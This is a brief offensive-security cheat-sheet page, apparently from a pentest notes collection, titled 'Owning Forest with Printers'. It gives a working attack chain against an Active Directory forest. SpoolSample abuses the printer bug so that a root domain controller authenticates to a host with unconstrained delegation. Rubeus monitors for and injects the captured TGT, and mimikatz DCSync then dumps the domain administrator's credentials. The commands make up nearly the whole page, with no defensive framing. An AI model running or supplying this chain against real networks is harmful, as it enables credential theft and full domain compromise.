# Owning Forest with Printers

If you get one computer which is configured with unconstrained delegation or you compromise the domain admin privilege and you can change the computer to unconstrained delegation, you can re-utilise the printer bug technique to get SYSTEM TGT&#x20;

```powershell
# To check our access to DC in the root domain
PS C:\> ls \\rdc01\pipe\spoolss

# To use Rubeus to monitor the returned TGT
C:\Tools> Rubeus.exe monitor /interval:5 /filteruser:RDC01$

# Force rdc01 to auth back to our monitor server which is configured with unconstrained delegation
PS C:\> .\SpoolSample.exe rdc01.xdrlab.local appsrv.prod.xdrlab.local

# Pass the Ticket
C:\> Rubeus.exe ptt /ticket:doIE9DCCBPCgAwIBBaEDAgEWooIEBDCCBABhggP8MIID+...

# Use mimikatz to get NTLM of admin user in the root domain
mimikatz # lsadump::dcsync /domain:xdrlab.local /user:xdrlab\administrator
```
